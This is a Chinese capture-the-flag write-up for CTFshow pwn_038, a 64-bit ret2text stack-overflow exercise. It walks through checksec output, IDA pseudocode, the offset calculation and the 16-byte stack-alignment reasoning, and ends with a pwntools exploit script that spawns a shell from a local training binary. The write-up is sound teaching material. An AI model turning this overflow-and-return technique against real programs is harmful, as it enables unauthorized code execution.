---
title: "CTFshow PWN 入门 pwn_038（64位栈溢出 ret2text 与栈对齐）"
date: "2026-12-06"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ret2text", "64位", "栈对齐"]
summary: "64 位程序利用 read 栈溢出（offset = 18），配合 ret gadget 满足 x86-64 16 字节栈对齐后跳转至 backdoor() 获取 shell。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_038`
- **题目来源**：CTFshow — PWN — 入门（`03_栈溢出`）
- **题目提示**：`It has system and '/bin/sh'. There is a backdoor function`（`Just easy ret2text&&64bit`）
- **目标**：利用 `read()` 造成的栈溢出覆盖返回地址，在满足 64 位栈对齐的前提下跳转至 `backdoor()` 获取 shell。

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-038/checksec.jpg)

- `Arch: amd64-64-little`：64 位小端序 ELF 可执行文件，栈上寄存器与返回地址均为 8 字节。
- `Stack: No canary found`：未开启 Canary 栈保护。
- `NX: NX enabled`：栈不可执行，但题目自带 `backdoor()`，直接 `ret2text` 即可。
- `PIE: No PIE (0x400000)`：未开启地址随机化，代码段地址固定。
- `Stripped: No`：保留符号表。

## 解题步骤

### 1. 静态分析：溢出点 `ctfshow()` 与后门函数 `backdoor()`

在 IDA 中查看输入函数 `ctfshow()` 的反编译伪代码：

![ctfshow 反编译伪代码](/assets/posts/ctfshow-pwn-038/ctfshow-ida.png)

```c
ssize_t ctfshow()
{
  _BYTE buf[10]; // [rsp+6h] [rbp-Ah] BYREF

  return read(fd: 0, buf, nbytes: 0x32u);
}
```

`buf` 仅有 10 字节，但 `read(0, buf, 0x32u)` 允许读入最多 `0x32`（50）字节，存在栈溢出漏洞。

再查看后门函数 `backdoor()` 的伪代码与反汇编：

![backdoor 伪代码](/assets/posts/ctfshow-pwn-038/backdoor-ida.png)

![backdoor 反汇编与起始地址 0x400657](/assets/posts/ctfshow-pwn-038/backdoor-disasm.png)

- `backdoor()` 起始地址为 `0x400657`（`win = 0x400657`），内部调用 `system("/bin/sh\n")`。

### 2. 推导栈帧偏移（`offset = 18`）

结合 `ctfshow()` 伪代码注释 `_BYTE buf[10]; // [rsp+6h] [rbp-Ah] BYREF`：

- 缓冲区 `buf` 起始位置距离 `rbp` 为 `0xA` 字节（10 字节）；
- 程序为 64 位（`amd64-64-little`），栈上保存的旧 `rbp`（Saved RBP）占 `8` 字节；
- 紧随其后即为 8 字节返回地址。

因此，覆盖到返回地址的偏移为：

`offset = 0xA + 8 = 10 + 8 = 18` 字节。

### 3. 为什么要多加一个 `ret`（16 字节栈对齐）？

使用 `ROPgadget` 查找一条单独的 `ret` 指令：

```text
ROPgadget --binary ./pwn | grep "ret"
0x0000000000400287 : ret
```

在 **x86-64 System V ABI**（尤其是 Ubuntu 18.04 及以上版本的 glibc）中，`system()` 内部会执行 SSE 指令（如 `movaps`），这类指令要求**内存地址必须按 16 字节对齐**；对应到函数调用约定上，就是**在执行 `call _system` 之前，`RSP` 必须是 16 的倍数**（`call` 压入 8 字节返回地址后，进入 `system` 时 `RSP % 16 == 8`）。

对比两种跳转情况：

1. **直接跳转 `p64(win)`（不加 `ret`）**：
   - `ctfshow()` 执行 `ret` 弹出返回地址后，`RSP % 16 == 0`；
   - 进入 `backdoor()`（`0x400657`）先执行 `push rbp`，`RSP` 变为 `RSP % 16 == 8`；
   - 随后 `call _system` 压入返回地址，进入 `system` 时 `RSP % 16 == 0`，**恰好与 ABI 要求的 `RSP % 16 == 8` 相差 8 字节**，导致 `system()` 内部执行 `movaps` 时触发段错误（SIGSEGV）崩溃。
2. **先跳 `p64(ret)` 再跳 `p64(win)`（加上 `0x400287`）**：
   - `ctfshow()` 的 `ret` 跳转到 `0x400287`，此时 `RSP % 16 == 0`；
   - `0x400287` 再执行一次 `ret` 弹出 `0x400657`，使 `RSP` 额外向高地址移动 8 字节，变为 `RSP % 16 == 8`；
   - 进入 `backdoor()` 执行 `push rbp` 后 `RSP % 16 == 0`，再 `call _system` 时进入 `system` 的 `RSP % 16 == 8`，**完美满足 16 字节栈对齐要求**，`system("/bin/sh")` 得以正常执行。

### 4. EXP 与运行结果

```python
from pwn import *

p = process('./pwn')
offset = 18
win = 0x400657
ret = 0x400287
payload = b'a' * 18 + p64(ret) + p64(win)
p.sendline(payload)
p.interactive()
```

本次 Payload 总长度为 `18 + 8 + 8 = 34` 字节，小于 `read` 的上限 `50` 字节。本地运行 `python3 exp.py` 成功拿到交互式 shell（执行 `ls` 可正常回显目录文件）：

![本地运行 exp.py 成功拿到 shell](/assets/posts/ctfshow-pwn-038/exp-run.jpg)

## 复盘

- **32 位 vs 64 位 `ret2text` 差异**：
  - 64 位程序 Saved RBP 占 8 字节（`offset = 0xXX + 8`），且 `No PIE` 常见基址为 `0x400000`。
  - 64 位调用 `system()` 时若遇到莫名其妙的崩溃（EOF / SIGSEGV），大概率是 **16 字节栈对齐**问题；在 `win` 地址前加一个 `ret` gadget（或跳过目标函数开头的 `push rbp`，如跳到 `0x400658`）使 `RSP` 偏移 8 字节即可解决。
